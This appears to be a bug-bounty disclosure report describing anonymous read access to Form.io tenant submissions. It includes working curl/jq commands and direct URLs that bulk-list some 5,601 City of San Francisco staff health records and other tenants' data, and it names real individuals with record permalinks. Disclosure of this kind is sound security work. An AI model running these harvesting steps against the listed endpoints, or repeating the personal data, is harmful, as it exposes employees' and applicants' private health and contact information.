# Unauthenticated Form.io submissions expose 5,700+ PII records, including employee health data

**Program / asset:** Form.io — wildcard `*.form.io`
**Severity:** High — CVSS 3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` = **7.5**
**Researchers:** [Pallavii5](https://github.com/Pallavii5), Palalvi
**Date:** 2026-12-13

---

## Summary

Several tenant projects under `*.form.io` allow **unauthenticated** visitors to list form submissions. A plain `GET` returns complete records: employee names, employee numbers, departments, work locations, health-clearance status, applicant emails/phones, business addresses, and financial data.

The cause is the forms' **Submission Access → Read All** rule including the project's **Anonymous** role. The API enforces the rule as configured; `/access` publishes the rule publicly, so the forms are easy to discover. Confirmed: **5,706+ records across four tenants**, including **5,601 City of San Francisco staff health-screening records**.

---

## Affected assets (direct URLs)

| # | Asset | Records | Direct URL |
|---|---|---|---|
| 1 | `sfds.form.io` — staff health screening | **5,601** | https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=1000 |
| 2 | `sfds.form.io` — cannabis grant applicants | **91** | https://sfds.form.io/cannabisgrantapplication/submission?limit=100 |
| 3 | `sfds.form.io` — vaccine signups | **2** | https://sfds.form.io/vaccine-signups/submission |
| 4 | `s9.form.io` — users / orders | **5** | https://s9.form.io/s9demouserform/submission · https://s9.form.io/hoe/order/submission |
| 5 | `nufsmbsa.form.io` — lab PI database | **4** | https://nufsmbsa.form.io/bsalabdatabase/submission |
| 6 | `carelogic.form.io` — users | **3** | https://carelogic.form.io/user/submission |

Access documents: https://sfds.form.io/access · https://s9.form.io/access · https://nufsmbsa.form.io/access · https://carelogic.form.io/access

---

## Steps to Reproduce

No account, cookie, token, or header is required.

1. Confirm the anonymous role and the public access matrix:

   ```bash
   curl -s https://sfds.form.io/access | jq '.roles.anonymous'
   # {"_id":"5e6febe6392a754cb3cf954d","title":"Anonymous","default":true}
   ```

2. Open the health-screening submissions directly:

   https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=3

   Response is `200` with three full records, e.g.:

   ```json
   {
     "panel2Department1": "dpwGsaPublicWorks",
     "panel2Firstname": "Guevara",
     "panel2PanelLastName": "Steve",
     "panel2DsWnumber": "210510",
     "panel2Division1": "Division of Survey",
     "panel7FieldsetAddressline1": "49SVN  3rd Floor",
     "cleartowork": "yes"
   }
   ```

3. Confirm the record count (limit caps at 1000, so page with `skip`):

   ```bash
   for s in 0 1000 2000 3000 4000 5000; do
     curl -s "https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=1000&skip=$s" | jq 'length'
   done
   # 1000 1000 1000 1000 1000 601  → 5,601 records
   ```

4. Open the cannabis applicant submissions (91 records):

   https://sfds.form.io/cannabisgrantapplication/submission?limit=100

5. Open the vaccine signups (2 records):

   https://sfds.form.io/vaccine-signups/submission

6. Open the other affected tenants:

   - https://s9.form.io/s9demouserform/submission
   - https://s9.form.io/hoe/order/submission
   - https://nufsmbsa.form.io/bsalabdatabase/submission
   - https://carelogic.form.io/user/submission

7. Open a single record to confirm per-record access:

   https://sfds.form.io/checkyourhealthforcitystaffv2/submission/608326073aaba79d425bebfe

8. Confirm no authentication is sent: none of the requests above include `x-jwt-token`, cookies, or `Authorization`.

A runnable version of these steps is in [`poc.sh`](poc.sh).

---

## Expected vs. Actual Behavior

**Expected:** submissions on a data-collection form should be readable only by the roles configured for access (e.g. Authenticated), or anonymous requests should receive `401` / a reduced public projection.

**Actual:** anonymous `GET /{form}/submission` returns `200` with every submission and all fields, including employee numbers and health-clearance status. The rule responsible is:

```json
{
  "type": "read_all",
  "roles": ["5e6febe6392a754cb3cf954d"]   // project's anonymous role
}
```

---

## Impact

- **5,601 employees**: first/last name, employee number, department, division, work location/floor, and health-clearance status.
- **91 cannabis grant applicants**: name, email, phone, business name/address, ownership %, tax number, licence types, rent/financial plans.
- **Vaccine signups**: name, email, phone, job, ZIP, age, health-risk answers, insurance carrier.
- **University lab data**: PI names, PI emails, rooms, research administrators, internal chart strings.
- **s9 / CareLogic**: user names, emails, customer orders (address/phone).

No authentication is needed, so the data can be harvested in bulk in minutes and joined with other datasets for phishing, spam, or identity correlation. Employee health information is sensitive under CCPA/CPRA (and GDPR where applicable).

---

## Supporting Material

### Sample record permalinks (all `200`, anonymous)

| Record | URL |
|---|---|
| SF health (Guevara/Steve) | https://sfds.form.io/checkyourhealthforcitystaffv2/submission/608326073aaba79d425bebfe |
| SF health (record 2) | https://sfds.form.io/checkyourhealthforcitystaffv2/submission/61ba0f45d71f902a787cec7f |
| Cannabis (Langford Brown) | https://sfds.form.io/cannabisgrantapplication/submission/5f88b277658daf0eeab36c0f |
| Vaccine (Henry Jiang) | https://sfds.form.io/vaccine-signups/submission/600b1169dc7abd2f078518bc |
| s9 (Juan Sanchez) | https://s9.form.io/s9demouserform/submission/5dfd35bc6c404f2596e2ac9e |
| NU lab (Surmeier, Jim) | https://nufsmbsa.form.io/bsalabdatabase/submission/61927913dce533363a5ca363 |
| CareLogic (user 1) | https://carelogic.form.io/user/submission/5d08dd020952e421e0f41240 |

### Raw evidence files

- [`evidence/sfds-health-sample.json`](evidence/sfds-health-sample.json) — 3 health records
- [`evidence/sfds-cannabis-sample.json`](evidence/sfds-cannabis-sample.json) — 2 applicant records
- [`evidence/sfds-vaccine-sample.json`](evidence/sfds-vaccine-sample.json) — 2 vaccine records
- [`evidence/s9-user-sample.json`](evidence/s9-user-sample.json) — 1 s9 user
- [`evidence/nufsmbsa-lab-sample.json`](evidence/nufsmbsa-lab-sample.json) — 2 lab records
- [`evidence/carelogic-user-sample.json`](evidence/carelogic-user-sample.json) — 3 user emails

### Generate a direct URL for every record

```bash
for s in 0 1000 2000 3000 4000 5000; do
  curl -s "https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=1000&skip=$s" \
    | jq -r '.[]._id'
done | sed 's#^#https://sfds.form.io/checkyourhealthforcitystaffv2/submission/#'
# 5,601 clickable record URLs
```

---

## Remediation Suggestions

1. **Per form (recommended):** Form.io builder → **Form → Access → Submissions → Read All** → replace *Anonymous* with *Authenticated* (or a specific role). Keep **Read Own** for user self-service.
2. **Via API:**

   ```bash
   curl -s -H "x-jwt-token: $TOKEN" "https://sfds.form.io/form/<FORM_ID>" -o form.json
   jq --arg auth "<AUTHENTICATED_ROLE_ID>" \
     '(.submissionAccess[] | select(.type=="read_all") | .roles) = [$auth]' \
     form.json > form.fixed.json
   curl -s -X PUT -H "x-jwt-token: $TOKEN" -H "Content-Type: application/json" \
     "https://sfds.form.io/form/<FORM_ID>" -d @form.fixed.json
   ```

3. **Verify:** the same anonymous URL should return `401`; the `/access` document should no longer list the anonymous role under `read_all`.
4. **Interim mitigation:** minimise fields on public forms (drop employee number/room/phone/financial fields), or split public lookup data from private records.

---

## References

- Form.io submission access and roles — https://help.form.io/userguide/forms/form-settings
- Form.io API documentation — https://apidocs.form.io/
- CWE-200: Exposure of Sensitive Information to an Unauthorized Actor
- CWE-359: Exposure of Private Personal Information to an Unauthorized Actor

---

## Pre-submission checklist

- [x] Clear, specific title
- [x] Numbered, reproducible steps with direct URLs
- [x] Expected vs. actual behavior
- [x] Impact assessment with record counts and data classes
- [x] Supporting material (permalinks + raw JSON evidence)
- [x] Remediation suggestions
- [x] Code blocks and Markdown formatting
- [x] Scope verified: `*.form.io` wildcard, read-only GETs
